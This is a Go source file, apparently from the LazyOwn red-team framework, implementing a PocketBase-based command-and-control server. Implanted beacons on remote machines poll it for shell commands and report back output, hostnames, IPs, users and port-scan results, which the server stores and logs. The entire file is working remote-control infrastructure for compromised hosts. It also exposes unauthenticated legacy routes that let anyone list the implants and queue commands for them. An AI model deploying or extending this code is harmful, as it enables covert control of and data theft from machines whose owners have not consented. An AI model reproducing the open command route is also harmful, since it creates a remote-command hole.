package main

import (
	"encoding/csv"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"os"
	"path/filepath"
	"regexp"
	"strings"
	"time"

	"github.com/pocketbase/dbx"
	"github.com/pocketbase/pocketbase"
	"github.com/pocketbase/pocketbase/apis"
	"github.com/pocketbase/pocketbase/core"
)

const (
	MaxCommandSize = 5000
	MaxOutputSize  = 100000
	MaxFrameSize   = 16 * 1024 * 1024
	SessionsDir    = "/home/grisun0/LazyOwn/sessions"
)

var (
	validClientIDRegex = regexp.MustCompile(`^[a-zA-Z0-9_-]{1,100}$`)
	beaconSessions     = NewBeaconSessionStore()
)

type beaconReport struct {
	Output         string `json:"output"`
	Command        string `json:"command"`
	Client         string `json:"client"`
	PID            int    `json:"pid"`
	Hostname       string `json:"hostname"`
	IPs            string `json:"ips"`
	User           string `json:"user"`
	DiscoveredIPs  string `json:"discovered_ips"`
	ResultPortScan string `json:"result_portscan"`
	ResultPWD      string `json:"result_pwd"`
}

func RegisterC2Routes(se *core.ServeEvent, app *pocketbase.PocketBase) {
	se.Router.POST("/login", func(e *core.RequestEvent) error {
		return HandleLogin(e, app)
	})

	se.Router.GET("/get_connected_clients", func(e *core.RequestEvent) error {
		return HandleGetConnectedClients(e, app)
	})

	se.Router.POST("/issue_command", func(e *core.RequestEvent) error {
		return HandleIssueCommandLegacy(e, app)
	})

	se.Router.POST("/api/beacon/handshake", func(e *core.RequestEvent) error {
		return HandleBeaconHandshake(e, app)
	})

	se.Router.GET("/api/lazybeacon/poll/{client_id}", func(e *core.RequestEvent) error {
		return HandleLazyBeaconPoll(e, app)
	})

	se.Router.POST("/api/lazybeacon/report/{client_id}", func(e *core.RequestEvent) error {
		return HandleLazyBeaconReport(e, app)
	})

	adminGroup := se.Router.Group("/api/c2/admin")
	adminGroup.Bind(apis.RequireSuperuserAuth())

	adminGroup.POST("/issue_command", func(e *core.RequestEvent) error {
		return HandleIssueCommand(e, app)
	})

	adminGroup.GET("/clients", func(e *core.RequestEvent) error {
		return HandleListClients(e, app)
	})

	adminGroup.GET("/results/{client_id}", func(e *core.RequestEvent) error {
		return HandleGetResults(e, app)
	})
}

func HandleBeaconHandshake(e *core.RequestEvent, app *pocketbase.PocketBase) error {
	raw, err := io.ReadAll(io.LimitReader(e.Request.Body, beaconMaxHandshakeLen+1))
	if err != nil {
		return e.BadRequestError("handshake body unreadable", nil)
	}
	if len(raw) == 0 || len(raw) > beaconMaxHandshakeLen {
		return e.BadRequestError("handshake body required", nil)
	}
	reply, keys, err := (&BeaconHybridResponder{}).Respond(raw)
	if err != nil {
		app.Logger().Warn("lazybeacon/2 handshake rejected", "error", err)
		return e.BadRequestError("invalid handshake", nil)
	}
	clientID := strings.TrimSpace(e.Request.Header.Get("X-LazyBeacon-Client"))
	if !validClientIDRegex.MatchString(clientID) {
		clientID = ""
	}
	sessionID := beaconSessions.Create(keys, clientID)
	if sessionID == "" {
		return e.InternalServerError("session allocation failed", err)
	}
	return e.JSON(http.StatusOK, EncodeHandshakeResponse(reply, sessionID))
}

func HandleLazyBeaconPoll(e *core.RequestEvent, app *pocketbase.PocketBase) error {
	clientID := e.Request.PathValue("client_id")
	if !validClientIDRegex.MatchString(clientID) {
		return e.BadRequestError("invalid client_id", nil)
	}
	sessionID := strings.TrimSpace(e.Request.Header.Get("X-LazyBeacon-Session"))
	if sessionID == "" || beaconSessions.Keys(sessionID) == nil {
		return e.JSON(http.StatusUnauthorized, map[string]any{"error": "beacon session required"})
	}
	if !beaconSessions.BindClient(sessionID, clientID) {
		return e.JSON(http.StatusForbidden, map[string]any{"error": "session client mismatch"})
	}

	if err := touchClient(e, app, clientID); err != nil {
		app.Logger().Warn("client registration failed", "client_id", clientID, "error", err)
	}

	command, err := pendingCommand(app, clientID)
	if err != nil {
		return e.InternalServerError("command lookup failed", err)
	}
	frame, err := beaconSessions.SealToBeacon(sessionID, []byte(command))
	if err != nil {
		return e.JSON(http.StatusBadRequest, map[string]any{"error": "invalid beacon session"})
	}
	return e.Blob(http.StatusOK, "application/octet-stream", frame)
}

func HandleLazyBeaconReport(e *core.RequestEvent, app *pocketbase.PocketBase) error {
	clientID := e.Request.PathValue("client_id")
	if !validClientIDRegex.MatchString(clientID) {
		return e.BadRequestError("invalid client_id", nil)
	}
	sessionID := strings.TrimSpace(e.Request.Header.Get("X-LazyBeacon-Session"))
	if sessionID == "" || beaconSessions.Keys(sessionID) == nil {
		return e.JSON(http.StatusUnauthorized, map[string]any{"error": "beacon session required"})
	}
	if !beaconSessions.BindClient(sessionID, clientID) {
		return e.JSON(http.StatusForbidden, map[string]any{"error": "session client mismatch"})
	}
	raw, err := io.ReadAll(io.LimitReader(e.Request.Body, MaxFrameSize+1))
	if err != nil {
		return e.BadRequestError("report frame unreadable", nil)
	}
	if len(raw) == 0 || len(raw) > MaxFrameSize {
		return e.BadRequestError("report frame required", nil)
	}
	plaintext, err := beaconSessions.OpenFromBeacon(sessionID, raw)
	if err != nil {
		app.Logger().Warn("lazybeacon/2 report rejected", "client_id", clientID, "error", err)
		return e.JSON(http.StatusBadRequest, map[string]any{"error": "invalid report"})
	}
	var report map[string]any
	if err := json.Unmarshal(plaintext, &report); err != nil {
		return e.JSON(http.StatusBadRequest, map[string]any{"error": "invalid report"})
	}
	if err := recordResult(e, app, clientID, report); err != nil {
		return e.InternalServerError("report could not be stored", err)
	}
	return e.JSON(http.StatusOK, map[string]any{"ok": true, "protocol": BeaconProtocolID})
}

func touchClient(e *core.RequestEvent, app *pocketbase.PocketBase, clientID string) error {
	clientRecord, err := app.FindFirstRecordByFilter(
		"c2_clients",
		"client_id = {:clientID}",
		dbx.Params{"clientID": clientID},
	)
	if err != nil {
		collection, colErr := app.FindCollectionByNameOrId("c2_clients")
		if colErr != nil {
			return colErr
		}
		clientRecord = core.NewRecord(collection)
		clientRecord.Set("client_id", clientID)
		clientRecord.Set("hostname", "Unknown")
		clientRecord.Set("ips", "Unknown")
		clientRecord.Set("os", "Unknown")
		clientRecord.Set("user", "Unknown")
		clientRecord.Set("pid", 0)
		clientRecord.Set("status", "active")
	}
	clientRecord.Set("last_seen", time.Now())
	return app.Save(clientRecord)
}

func pendingCommand(app *pocketbase.PocketBase, clientID string) (string, error) {
	record, err := app.FindFirstRecordByFilter(
		"c2_commands",
		"client_id = {:clientID} && status = 'pending'",
		dbx.Params{"clientID": clientID},
	)
	if err != nil {
		return "", nil
	}
	command := record.GetString("command")
	record.Set("status", "delivered")
	if err := app.Save(record); err != nil {
		return "", err
	}
	return command, nil
}

func recordResult(e *core.RequestEvent, app *pocketbase.PocketBase, clientID string, report map[string]any) error {
	raw, err := json.Marshal(report)
	if err != nil {
		return err
	}
	var data beaconReport
	if err := json.Unmarshal(raw, &data); err != nil {
		return err
	}

	clientRecord, err := app.FindFirstRecordByFilter(
		"c2_clients",
		"client_id = {:clientID}",
		dbx.Params{"clientID": clientID},
	)
	if err != nil {
		collection, colErr := app.FindCollectionByNameOrId("c2_clients")
		if colErr != nil {
			return colErr
		}
		clientRecord = core.NewRecord(collection)
		clientRecord.Set("client_id", clientID)
	}
	clientRecord.Set("hostname", truncate(data.Hostname, 255))
	clientRecord.Set("ips", truncate(data.IPs, 500))
	clientRecord.Set("os", truncate(data.Client, 50))
	clientRecord.Set("user", truncate(data.User, 100))
	clientRecord.Set("pid", data.PID)
	clientRecord.Set("last_seen", time.Now())
	clientRecord.Set("status", "active")
	if err := app.Save(clientRecord); err != nil {
		return err
	}

	resultsCollection, err := app.FindCollectionByNameOrId("c2_results")
	if err != nil {
		return err
	}
	resultRecord := core.NewRecord(resultsCollection)
	resultRecord.Set("client_id", clientID)
	resultRecord.Set("command", truncate(data.Command, MaxCommandSize))
	resultRecord.Set("output", truncate(data.Output, MaxOutputSize))
	resultRecord.Set("hostname", truncate(data.Hostname, 255))
	resultRecord.Set("pwd", truncate(data.ResultPWD, 1000))
	resultRecord.Set("received_at", time.Now())
	if err := app.Save(resultRecord); err != nil {
		return err
	}

	if err := writeLogCSV(clientID, data); err != nil {
		app.Logger().Warn("report CSV log failed", "client_id", clientID, "error", err)
	}
	app.Logger().Info("lazybeacon/2 report accepted", "client_id", clientID)
	return nil
}

func HandleLogin(e *core.RequestEvent, app *pocketbase.PocketBase) error {
	username := e.Request.FormValue("username")
	password := e.Request.FormValue("password")

	if username == "" || password == "" {
		return e.BadRequestError("username and password are required", nil)
	}

	superusers, err := app.FindRecordsByFilter(
		"_superusers",
		"email = {:email}",
		"",
		1,
		0,
		dbx.Params{"email": username},
	)
	if err != nil || len(superusers) == 0 {
		return e.UnauthorizedError("invalid credentials", nil)
	}
	if !superusers[0].ValidatePassword(password) {
		return e.UnauthorizedError("invalid credentials", nil)
	}
	return e.JSON(http.StatusOK, map[string]any{
		"status":  "success",
		"message": "Login successful",
	})
}

func HandleGetConnectedClients(e *core.RequestEvent, app *pocketbase.PocketBase) error {
	cutoff := time.Now().Add(-60 * time.Second)
	records, err := app.FindRecordsByFilter(
		"c2_clients",
		"last_seen >= {:cutoff}",
		"-last_seen",
		100,
		0,
		dbx.Params{"cutoff": cutoff},
	)
	if err != nil {
		return e.JSON(http.StatusOK, map[string]any{"connected_clients": []string{}})
	}
	clients := make([]string, len(records))
	for i, r := range records {
		clients[i] = r.GetString("client_id")
	}
	return e.JSON(http.StatusOK, map[string]any{"connected_clients": clients})
}

func HandleIssueCommandLegacy(e *core.RequestEvent, app *pocketbase.PocketBase) error {
	clientID := e.Request.FormValue("client_id")
	command := e.Request.FormValue("command")
	if err := enqueueCommand(app, clientID, command); err != nil {
		return e.BadRequestError(err.Error(), nil)
	}
	return e.JSON(http.StatusOK, map[string]any{"status": "success"})
}

func HandleIssueCommand(e *core.RequestEvent, app *pocketbase.PocketBase) error {
	var data struct {
		ClientID string `json:"client_id" form:"client_id"`
		Command  string `json:"command" form:"command"`
	}
	if err := e.BindBody(&data); err != nil {
		return e.BadRequestError("invalid request body", nil)
	}
	if err := enqueueCommand(app, data.ClientID, data.Command); err != nil {
		return e.BadRequestError(err.Error(), nil)
	}
	return e.JSON(http.StatusOK, map[string]any{"status": "success"})
}

func enqueueCommand(app *pocketbase.PocketBase, clientID, command string) error {
	if !validClientIDRegex.MatchString(clientID) {
		return fmt.Errorf("invalid client_id")
	}
	if command == "" || len(command) > MaxCommandSize {
		return fmt.Errorf("invalid command length")
	}
	collection, err := app.FindCollectionByNameOrId("c2_commands")
	if err != nil {
		return err
	}
	record := core.NewRecord(collection)
	record.Set("client_id", clientID)
	record.Set("command", command)
	record.Set("issued_at", time.Now())
	record.Set("status", "pending")
	return app.Save(record)
}

func writeLogCSV(clientID string, data beaconReport) error {
	if err := os.MkdirAll(SessionsDir, 0755); err != nil {
		return err
	}
	sanitizedID := strings.Map(func(r rune) rune {
		if (r >= 'a' && r <= 'z') || (r >= 'A' && r <= 'Z') ||
			(r >= '0' && r <= '9') || r == '_' || r == '-' {
			return r
		}
		return -1
	}, clientID)
	logFile := filepath.Join(SessionsDir, sanitizedID+".log")
	file, err := os.OpenFile(logFile, os.O_CREATE|os.O_WRONLY|os.O_APPEND, 0644)
	if err != nil {
		return err
	}
	defer file.Close()
	writer := csv.NewWriter(file)
	defer writer.Flush()
	fileInfo, _ := os.Stat(logFile)
	if fileInfo.Size() == 0 {
		if err := writer.Write([]string{
			"client_id", "os", "pid", "hostname", "ips", "user",
			"discovered_ips", "result_portscan", "result_pwd", "command", "output",
		}); err != nil {
			return err
		}
	}
	return writer.Write([]string{
		sanitizedID,
		truncate(data.Client, 100),
		truncate(fmt.Sprintf("%d", data.PID), 20),
		truncate(data.Hostname, 100),
		truncate(data.IPs, 100),
		truncate(data.User, 50),
		truncate(data.DiscoveredIPs, 1000),
		truncate(data.ResultPortScan, 1000),
		truncate(data.ResultPWD, 1000),
		truncate(data.Command, 500),
		truncate(data.Output, 1000),
	})
}

func HandleListClients(e *core.RequestEvent, app *pocketbase.PocketBase) error {
	records, err := app.FindRecordsByFilter("c2_clients", "", "-last_seen", 100, 0)
	if err != nil {
		return e.InternalServerError("client query failed", err)
	}
	clients := make([]map[string]any, len(records))
	for i, r := range records {
		clients[i] = map[string]any{
			"id":        r.Id,
			"client_id": r.GetString("client_id"),
			"hostname":  r.GetString("hostname"),
			"ips":       r.GetString("ips"),
			"os":        r.GetString("os"),
			"user":      r.GetString("user"),
			"pid":       r.GetInt("pid"),
			"last_seen": r.GetDateTime("last_seen"),
			"status":    r.GetString("status"),
		}
	}
	return e.JSON(http.StatusOK, clients)
}

func HandleGetResults(e *core.RequestEvent, app *pocketbase.PocketBase) error {
	clientID := e.Request.PathValue("client_id")
	if !validClientIDRegex.MatchString(clientID) {
		return e.BadRequestError("invalid client_id", nil)
	}
	records, err := app.FindRecordsByFilter(
		"c2_results",
		"client_id = {:clientID}",
		"-received_at",
		100,
		0,
		dbx.Params{"clientID": clientID},
	)
	if err != nil {
		return e.InternalServerError("result query failed", err)
	}
	results := make([]map[string]any, len(records))
	for i, r := range records {
		results[i] = map[string]any{
			"id":          r.Id,
			"command":     r.GetString("command"),
			"output":      r.GetString("output"),
			"hostname":    r.GetString("hostname"),
			"pwd":         r.GetString("pwd"),
			"received_at": r.GetDateTime("received_at"),
		}
	}
	return e.JSON(http.StatusOK, results)
}

func truncate(s string, maxLen int) string {
	if len(s) <= maxLen {
		return s
	}
	return s[:maxLen]
}
